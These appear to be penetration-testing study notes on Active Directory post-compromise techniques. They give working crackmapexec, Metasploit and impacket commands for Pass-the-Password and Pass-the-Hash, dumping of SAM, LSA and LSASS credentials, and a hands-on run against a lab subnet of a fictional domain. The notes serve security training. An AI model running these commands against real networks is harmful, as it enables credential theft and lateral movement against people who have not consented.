# Introduction
Post-compromise attacks involve exploiting an established foothold in an Active Directory environment to expand access, escalate privileges, and compromise additional systems. Common techniques include credential dumping, Kerberoasting, Pass-the-Hash, token impersonation, and lateral movement to achieve broader domain access.

# Pass Attacks
## Pass the Password / Pass the Hash
Pass-the-Password uses captured plaintext credentials to authenticate to other systems, while Pass-the-Hash (PtH) uses an account's NTLM password hash without recovering the original password. Both techniques can enable lateral movement across domain-joined systems when the compromised account has sufficient access.

Methods:
1. Pass the password, Pass around the SMB in our network. 
	`crackmapexec smb <ip/cidr> -u <user> -d <domain> -p <password>`
2. Grab some local hashes
	1.  on Metasploit, use `exploit/windows/smb/psexec`
		In the `meterpreter session` > `hashdump`
	2. Or, using `impacket-secretsdump`
		`impacket-secretsdump ECORP.local/EAlderson:EA@DU443@<ip>`
3. Pass the Hash
	`crackmapexec smb <ip/cidr> -u <user> -H <hash> --local-auth`
	we can also dump the the SAM hashes:
	`crackmapexec smb <ip/cidr> -u <user> -H <hash> --local-auth --sam`
	enumerate shares:
	`crackmapexec smb <ip/cidr> -u <user> -H <hash> --local-auth --shares`
	dumping the LSA (local security authority) secrets:
	`crackmapexec smb <ip/cidr> -u <user> -H <hash> --local-auth --lsa`
	(list crackmapexec smb modules):
	`crackmapexec smb -L`
	dumping lsass with lsassy:
	`crackmapexec smb <ip/cidr> -u <user> -H <hash> --local-auth -M lsassy`

Hands-on:
1. `crackmapexec smb 192.168.122.0/24 -u EAlderson -d ECORP.local -p EA@DU443`
2. `crackmapexec smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth`
3. `crackmapexec smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth --sam`
4. `crackmapexec smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth --shares`
5. `crackmapexec smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth --lsa`
6. `crackmapexec smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth -M lsassy`